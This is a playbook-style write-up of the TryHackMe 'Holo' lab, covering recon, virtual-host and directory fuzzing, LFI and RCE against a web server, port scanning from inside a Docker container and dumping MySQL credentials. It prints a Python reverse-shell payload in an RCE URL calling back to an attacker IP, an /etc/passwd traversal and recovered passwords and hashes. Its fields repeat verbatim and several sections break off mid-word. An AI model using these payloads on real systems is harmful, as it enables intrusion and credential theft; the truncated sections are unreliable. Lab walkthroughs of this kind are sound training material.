# Holo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12F4A6BE6E66431C`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Holo.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Holo.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

_Use this task to submit all the flags found in the Holo Network._ Answer the questions below What flag can be found inside of the container? <REDACTED_FLAG>* What flag can be found after gaining user on L-SRV01? <REDACTED_FLAG>* What flag can be found after rooting L-SRV01? <REDACTED_FLAG>* What flag can be found on the Web Application on S-SRV01? <REDACTED_FLAG>* What flag can be found after rooting S-SRV01? <REDACTED_FLAG>* What flag can be found after gaining user on PC-FILESRV01? <REDACTED_FLAG>* What flag can be found after rooting PC-FILESRV01? HOLO

## Concept

_Use this task to submit all the flags found in the Holo Network._ Answer the questions below What flag can be found inside of the container? <REDACTED_FLAG>* What flag can be found after gaining user on L-SRV01? <REDACTED_FLAG>* What flag can be found after rooting L-SRV01? <REDACTED_FLAG>* What flag can be found on the Web Application on S-SRV01? <REDACTED_FLAG>* What flag can be found after rooting S-SRV01? <REDACTED_FLAG>* What flag can be found after gaining user on PC-FILESRV01? <REDACTED_FLAG>* What flag can be found after rooting PC-FILESRV01? HOLO

## Objective

_Use this task to submit all the flags found in the Holo Network._ Answer the questions below What flag can be found inside of the container? <REDACTED_FLAG>* What flag can be found after gaining user on L-SRV01? <REDACTED_FLAG>* What flag can be found after rooting L-SRV01? <REDACTED_FLAG>* What flag can be found on the Web Application on S-SRV01? <REDACTED_FLAG>* What flag can be found after rooting S-SRV01? <REDACTED_FLAG>* What flag can be found after gaining user on PC-FILESRV01? <REDACTED_FLAG>* What flag can be found after rooting PC-FILESRV01? HOLO

## Prerequisites

- Install: sudo apt install sshuttle

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Intro Generation One
- Kill Chain
- CLR - Commonly Lacking Radiation
- Initial Recon NOT EVERY GEEK WITH A COMMODORE 64 CAN HACK INTO NASA!

## Tools

nmap, gobuster, feroxbuster, dirb, burpsuite, curl, wget, netcat, python, strings, file, wireshark, tcpdump, hashcat, john, openssl

## Phases

### analysis: Intro Generation One

Welcome to Holo! Holo is an Active Directory and Web Application attack lab that teaches core web attack vectors and advanced\obscure Active Directory attacks along with general red teaming methodology and concepts. In this lab, you will learn and explore the following topics: .NET basics Web application exploitation AV evasion Whitelist and container escapes Pivoting Operating with a C2 (Command and Control) Framework Post-Exploitation Situational Awareness Active Directory attacks You will lea

Documented artifact:
Situational awareness refers to the ability to understand the current state of an environment and its potential future developments, so as to identify potential risks and opportunities. This includes understanding the current state of a system, its vulnerabilities, and the potential impact of different events or actions. It is a key component of effective decision-making, risk management, and incident response, and is essential in various fields such as security, military, and emergency management.

A DLL (Dynamic Link Library) is a type of file that contains a set of instructions that other programs can use. If a DLL is found to have a vulnerability, it means that there is a weakness or flaw in the code that could potentially be exploited by an attacker. This could lead to unauthorized access or control of the system or application that is using the vulnerable DLL. It is important to keep all software and DLLs up to date in order to mitigate any known vulnerabil

### analysis: Kill Chain

[Overview and Background Section] [Task 1] Generation 1 - An Overview of Holo [Task 2] Patching Into the Matrix - Get Connected! [Task 3] Kill Chain - Well, you're already here [Task 4] Flag Submission Panel - Submit your flags here [Exploitation Guide] [Task 8] and [Task 11] - Enumerating Files and Subdomains found on L-SRV01 [Task 11] and [Task 12] Exploiting RCE and LFI vulnerabilities found on L-SRV01 [Task 14] Enumerating a Docker container [Task 15] Enumerating the Docker host from L-SRV02

Documented artifact:
NTLM relay is a type of cyber attack that occurs when an attacker is able to intercept and forward NTLM authentication requests to a remote server, allowing them to gain unauthorized access to the target system. This type of attack is often accomplished by exploiting a vulnerability in the SMB protocol, which is used for file and printer sharing in Windows networks. The goal of a remote NTLM relay attack is to gain access to sensitive information or to take control of a target system. It is a type of advanced persistent threat (APT) and it is important to have proper security measures in place to detect and prevent it.

NTLM (NT LAN Manager) es un protocolo de seguridad desarrollado por Microsoft que proporciona autenticación y autorización para redes basadas en Windows. Es utilizado para autenticar a los usuarios en un dominio de Active Directory y proporciona seguridad mediante el cifrado de las contraseñas. Un ejemplo de su uso es cuando un usuario intenta acc

### analysis: CLR - Commonly Lacking Radiation

An integral part of working with Windows and other operating system implementations is understanding C# and its underlying technology, .NET. Many Windows applications and utilities are built in C# as it allows developers to interact with the CLR and Win32 API. We will cover the infrastructure behind .NET and its use cases within Windows further below. .NET uses a run-time environment known as the Common Language Runtime (CLR). We can use any .NET language (C#, PowerShell, etc.) to compile into t

Documented artifact:
CLR (Common Language Runtime) is the execution engine of the .NET Framework. It provides a common runtime environment for all .NET languages, such as C# and VB.NET. It manages memory and thread allocation, garbage collection, and provides security and exception handling.

Win32 API is a set of functions provided by the Windows operating system. These functions allow developers to interact with the underlying operating system and perform tasks such as creating and manipulating files, interacting with the registry, and creating and controlling windows. C# can call Win32 API functions through P/Invoke (Platform Invoke) mechanism.

CLR (Common Language Runtime) and Win32 API (Application Programming Interface) are two different technologies that are used in Windows application development.

The CLR is a runtime environment provided by .NET framework that runs .NET code, manages memory, and provides security. It enables cross-language integration and cross-language ex

### recon: Initial Recon NOT EVERY GEEK WITH A COMMODORE 64 CAN HACK INTO NASA!

Before we get too overzealous in attacking web servers and hacking the world, we need to identify our scope and perform some initial recon to identify assets. Your trusted agent has informed you that the scope of the engagement is 10.200.x.0/24 and {target_ip}/24. To begin the assessment, you can scan the ranges provided and identify any public-facing infrastructure to obtain a foothold. Nmap is a commonly used port scanning tool that is an industry-standard that is fast, reliable, and comes w

**Expected:** The last octet refers to the last 8 bits or 1 byte of an IP address. In an IPv4 address, the last octet represents the number assigned to the individual host on a network. An example of a last octet in an IP address is {target_ip}, where 100 is the last octet.

┌──(kali㉿kali)-[~]
└─$ nmap -sV -sC -p- -v {target_ip}/24
Starting Nmap 7.93 ( https://nmap.org ) at 2023-01-30 12:47 EST
NSE: Loaded 155 scripts for scanning.
NSE: Script Pre-scanning.
Initiating NSE at 12:47
Completed NSE at 12:47, 0.00s elapsed
Initiating NSE at 12:47
Completed NSE at 12:47, 0.00s elapsed
Initiating NSE at 12:47
Completed NSE at 12:47, 0.00s elapsed
Initiating Ping Scan at 12:47
Scanning 256 hosts [2 ports/host]
Completed Ping Scan at 12:47, 12.84s elapsed (256 total hosts)
Initiating Parallel DNS resolution of 2 hosts. at 12:47
Completed Parallel DNS resolution of 2 hosts. at 12:47, 0.01s elapsed
Nmap scan report for {target_ip} [host down]
Nmap scan report for {target_ip} [host down]
Nmap scan report f

### exploitation: Web App Exploitation Punk Rock 101 err Web App 101

After scanning the Network range, you discover a public-facing Web server. You take to your keyboard as you begin enumerating the Web Application's attack surface. Your target is L-SRV01 found from initial reconnaissance. Important Note: a large number of users have reported L-SRV01 is crashing. This is likely due to multiple people running Gobuster and WFuzz at once. It is highly recommended that you reduce the thread count while attempting file/directory enumeration on L-SRV01. Virtual Hosts o

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nano /etc/hosts
[sudo] password for kali: 
                                                                                              
┌──(kali㉿kali)-[~]
└─$ tail /etc/hosts
{target_ip} selfservice.windcorp.thm
{target_ip} selfservice.dev.windcorp.thm
{target_ip} team.thm
{target_ip} dev.team.thm
{target_ip} set.windcorp.thm
{target_ip} Osiris.windcorp.thm Osiris osiris.windcorp.thm
{target_ip}  UNATCO
{target_ip} jack.thm
127.0.0.1    newcms.mofo.pwn
{target_ip} holo.live

uhmm not work (resetting)

┌──(kali㉿kali)-[~]
└─$ wfuzz -u holo.live -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.holo.live" --hc 404    
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer

### exploitation: Web App Exploitation What the Fuzz?

Now that we have a basic idea of the web server's virtual host infrastructure, we can continue our asset discovery by brute-forcing directories and files. Your target is still L-SRV01 found from initial reconnaissance. HTTP and HTTPS (DNS included) are the single most extensive and most complex set of protocols that make up one entity that we know as the Web. Due to its complexity, many vulnerabilities are introduced on both the client-side and server-side. Asset discovery is the most critical p

**Expected:** ──(kali㉿kali)-[~/Downloads]
└─$ feroxbuster -u http://admin.holo.live -w /usr/share/wordlists/dirb/common.txt -k -t 64 -x php -s 200

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.7.2
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://admin.holo.live
 🚀  Threads               │ 64
 📖  Wordlist              │ /usr/share/wordlists/dirb/common.txt
 👌  Status Codes          │ [200]
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.7.2
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 💲  Extensions            │ [php]
 🏁  HTTP methods          │ [GET]
 🔓  Insecure              │ true
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the S

### exploitation: Web App Exploitation LEEROY JENKINS!

For the following sections on web application exploitation, we have provided a development instance of a test server to practice attacks before moving over to the actual production web server. To set up the test environment, you will need to install apache 2, PHP, and the environment files. Follow the steps outlined below. 1. apt install apache2 php 2. edit configuration files to use port 8080 3. systemctl start apache2 4. wget https://github.com/Sq00ky/holo-bash-portscanner/raw/main/holo-playgr

Documented artifact:
┌──(root㉿kali)-[/var/www/html]
└─# unzip holo.zip 
Archive:  holo.zip
  inflating: index.php               
  inflating: lfi.php                 
 extracting: phpinfo.php             
  inflating: rce.php                 
 extracting: robots.txt              
   creating: secretdir/
  inflating: secretdir/catpics.jpg   
  inflating: secretdir/pizza.png     
 extracting: secretdir/test.txt      
                                                                                              
┌──(root㉿kali)-[/var/www/html]
└─# ls
holo.zip    index.nginx-debian.html  lfi.php      rce.php     secretdir
index.html  index.php                phpinfo.php  robots.txt  test

### analysis: What is this? Vulnversity?

Now that you understand the file structure and infrastructure behind the webserver, you can begin attacking it. Based on technical errors and misconfigurations found on the webserver, we can assume that the developer is not highly experienced. Use the information that you have already identified from asset discovery to move through the attack methodically. From OWASP, "Local file inclusion (also known as LFI) is the process of including files, that are already locally present on the server, thro

**Expected:** practicing

http://localhost/lfi.php?file=/../../../../../../../../../../etc/passwd

root:x:0:0:root:/root:/usr/bin/zsh .....

https://book.hacktricks.xyz/pentesting-web/file-inclusion

http://localhost/rce.php?cmd=hostname

Hello kali

http://localhost/rce.php?cmd=python%20-c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((%2210.8.19.103%22,1337));os.dup2(s.fileno(),0);%20os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import%20pty;%20pty.spawn(%22bash%22)%27

┌──(kali㉿kali)-[~/Downloads/hacked]
└─$ rlwrap nc -lvnp 1337
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::1337
Ncat: Listening on 0.0.0.0:1337
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:52008.
www-data@kali:/var/www/html$ whoami
whoami
www-data
www-data@kali:/var/www/html$ ls
ls
holo.zip    index.nginx-debian.html  lfi.php	  rce.php     secretdir
index.html  index.php		     phpinfo.php  robots.txt  test

Holo

http://dev.holo.live/img.ph

### exploitation: Web App Exploitation Remote Control Empanadas

Now that you have access to the administrator subdomain, you can fuzz for remote code execution and attempt to identify a specific parameter that you can exploit to gain arbitrary access to the machine. Remote code execution, also known as arbitrary code execution, allows you to execute commands or code on a remote system. RCE can often exploit this by controlling a parameter utilized by a web server. One method of attempting to identify RCE is by fuzzing for a vulnerable parameter using Wfuzz.

**Expected:** view-source:http://admin.holo.live/dashboard.php

or another way

┌──(kali㉿kali)-[~/Downloads/hacked]
└─$ wfuzz -b PHPSESSID=c737kfeuf6qa50n48s79ao2g61 -w /usr/share/seclists/Discovery/Web-Content/api/objects.txt --hw 1052 http://admin.holo.live/dashboard.php?FUZZ=id
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://admin.holo.live/dashboard.php?FUZZ=id
Total requests: 3132

=====================================================================
ID           Response   Lines    Word       Chars       Payload                      
==

### analysis: Situational Awareness Docker? I hardly even know her!

Now that we have gained a shell onto the webserver, we need to perform some situational awareness to figure out where we are. We know from looking through some files when we exploited LFI that this may be a container. We can run some further enumeration and information gathering to identify whether that is true or not and anyway misconfigurations that might allow us to escape the container. From the Docker documentation, "A container is a standard unit of software that packages up code and all i

**Expected:** www-data@44e16cf97cc5:/var/www/admin$ cd / && ls -lah
cd / && ls -lah
total 340K
drwxr-xr-x   1 root root 4.0K Jan 31 21:54 .
drwxr-xr-x   1 root root 4.0K Jan 31 21:54 ..
-rwxr-xr-x   1 root root    0 Jan 31 21:54 .dockerenv
-rw-r--r--   1 root root 260K Jan  4  2021 apache.tar
drwxr-xr-x   1 root root 4.0K Jan 16  2021 bin
drwxr-xr-x   2 root root 4.0K Apr 24  2018 boot
drwxr-xr-x   5 root root  360 Jan 31 21:54 dev
drwxr-xr-x   1 root root 4.0K Jan 31 21:54 etc
drwxr-xr-x   2 root root 4.0K Apr 24  2018 home
drwxr-xr-x   1 root root 4.0K May 23  2017 lib
drwxr-xr-x   1 root root 4.0K Jan 16  2021 lib64
drwxr-xr-x   2 root root 4.0K Sep 21  2020 media
drwxr-xr-x   2 root root 4.0K Sep 21  2020 mnt
drwxr-xr-x   2 root root 4.0K Sep 21  2020 opt
dr-xr-xr-x 143 root root    0 Jan 31 21:54 proc
drwx------   2 root root 4.0K Sep 21  2020 root
drwxr-xr-x   1 root root 4.0K Jan 16  2021 run
drwxr-xr-x   1 root root 4.0K Jan 16  2021 sbin
drwxr-xr-x   2 root root 4.0K Sep 21  2020 srv
dr-xr-

### analysis: Situational Awareness Living off the LANd

We now know that we are in a docker container. Since we know that we are in a docker container, we can continue with situation awareness and enumeration to determine what we can do and what other paths we can take to continue attacking this server. A critical part of situational awareness is identifying network and host information. This can be done via port scanning and network tooling. In this task, we will be covering using what we have at our disposal in a limited environment to gain informa

```bash
──(kali㉿kali)-[~]
└─$ mkdir Holo

┌──(kali㉿kali)-[~]
└─$ cd Holo

┌──(kali㉿kali)-[~/Holo]
└─$ nano bash_scan.sh

┌──(kali㉿kali)-[~/Holo]
└─$ bash bash_scan.sh
53 is open
80 is open
443 is open
8443 is open
8080 is open

┌──(kali㉿kali)-[~/Holo]
└─$ cat bash_scan.sh
#!/bin/bash
ports=(21 22 53 80 443 3306 8443 8080)
for port in ${ports[@]}; do
timeout 1 bash -c "echo \"Port Scan Test\" > /dev/tcp/{target_ip}/$port && echo $port is open || /dev/null"
done

┌──(kali㉿kali)-[~/Holo]
└─$ ping {target_ip}
PING {target_ip} ({target_ip}) 56(84) bytes of data.
64 bytes from {target_ip}: icmp_seq=1 ttl=128 time=14.8 ms
64 bytes from {target_ip}: icmp_seq=2 ttl=128 time=17.5 ms
^C
--- {target_ip} ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1016ms
rtt min/avg/max/mdev = 14.788/16.167/17.547/1.379 ms

┌──(kali㉿kali)-[~/Holo]
└─$ nano python_scan.py

┌──(kali㉿kali)-[~/Holo]
└─$ python3 python_scan.py
Port  21  is closed
Port  22  is closed
Port  53  is open
Port  80  is open
Port  443  is open
Port  3306  is closed
Port  8443  is open
Port  8080  is open

┌──(kali㉿kali)-[~/Holo]
└─$ cat python_scan.py
#!/usr/bin/python3
import socket
host = "{target_ip}"
portList = [21,22,53,80,443,3306,8443,8080]
for port in portList:
 s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
 try:
  s.connect((host,port))
  print("Port ", port, " is open")
 except:
  print("Port ", port, " is closed")

┌──(kali㉿kali)-[~/Holo]
└─$ nc -zv {target_ip} 80
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Connected to {target_ip}:80.
Ncat: 0 bytes sent, 0 bytes received in 0.12 seconds.

another ways

for i in {1..10000};do 2>/dev/null > /dev/tcp/{target_ip}/$i && echo Port $i open;done
for port in {1..10000}; do timeout 2 nc -znv {target_ip} $port 2>&1 | grep open ; done

www-data@44e16cf97cc5:/var/www/admin$ ifconfig
ifconfig
eth0: flags=4163  mtu 1500
        inet {target_ip}  netmask {target_ip}  broadcast {target_ip}
        ether 02:42:c0:a8:64:64  txqueuelen 0  (Ethernet)
        RX packets 6025  bytes 443465 (443.4 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 5387  bytes 11078485 (11.0 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73  mtu 65536
        inet 127.0.0.1  netmask {target_ip}
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 482  bytes 284969 (284.9 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 482  bytes 284969 (284.9 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

The gateway of the container can be determined with `arp -a`

www-data@44e16cf97cc5:/var/www/admin$ arp -a
arp -a
ip-192-168-100-1.eu-west-1.compute.internal ({target_ip}) at 02:42:f9:82:98:8f [ether] on eth0

or another way

www-data@44e16cf97cc5:/var/www/admin$ route -nv
route -nv
Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         {target_ip}   0.0.0.0
```

**Expected:** showcase both bash and python port scanners that you can utilize as both are common to have inside of a system or container and other tricks that can be used, such as Netcat and statically compiled binaries.

### analysis: Situational Awareness Dorkus Storkus - Protector of the Database

Continuing with situational awareness, we can begin looking for any interesting configuration files or other pieces of information that we can gather without actively exploiting the box. We can also attempt to loot services on the device, such as MySQL. Since we know the server we are attacking is a web server, we can assume it runs some SQL or database on the backend. Often, these databases may be secure from someone accessing them from the outside, but when on the server, they are often very i

```text
www-data@44e16cf97cc5:/var/www/admin$ cat db_connect.php
cat db_connect.php

www-data@2e332f92060f:/var/www/admin$ mysql -h {target_ip} -u admin -p
mysql -h {target_ip} -u admin -p
Enter password: <REDACTED_SECRET>

Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 11
Server version: 8.0.22-0ubuntu0.20.04.2 (Ubuntu)

Copyright (c) 2000, 2020, Oracle and/or its affiliates. All rights reserved.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> show tables;
show tables;
ERROR 1046 (3D000): No database selected
mysql> sshow databases;
show databases;
+--------------------+
| Database           |
+--------------------+
| DashboardDB        |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
5 rows in set (0.00 sec)

mysql> use DashboardDB;
use DashboardDB;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables;
show tables;
+-----------------------+
| Tables_in_DashboardDB |
+-----------------------+
| users                 |
+-----------------------+
1 row in set (0.00 sec)

mysql> select * from users;
select * from users;
+----------+-----------------+
| username | password        |
+----------+-----------------+
| admin    | DBManagerLogin! |
| gurag    | AAAA            |
+----------+-----------------+
2 rows in set (0.00 sec)

mysql> SELECT host,User,authentication_string FROM mysql.user
SELECT host,User,authentication_string FROM mysql.user
    -> ;
;
+-----------+------------------+------------------------------------------------------------------------+
| host      | User             | authentication_string                                                  |
+-----------+------------------+------------------------------------------------------------------------+
| %         | admin            | *02D701F019C45F2BE1D152EA4509C139974EE8B2                              |
| %         | administrator    | $A$005$)k<W	S[3i:9C7dd9Eu6xL/ojODpSLvhIIwFtLVE6zEzZgOF7eYuMoC42A |
| localhost | debian-sys-maint | $A$005$U,n)j%9RH"KBY
                                                     MeYqasnTpT0Ah/QLu8ozAfGjmRknDsw2Kvq1YossNVX99 |
| localhost | mysql.infoschema | $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED |
| localhost | mysql.session    | $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED |
| localhost | mysql.sys        | $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED |
| localhost | root             |                                                                        |
+-----------+------------------+------------------------------------------------------------------------+
7 rows in set (0.00 sec)
```

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Holo.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Holo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
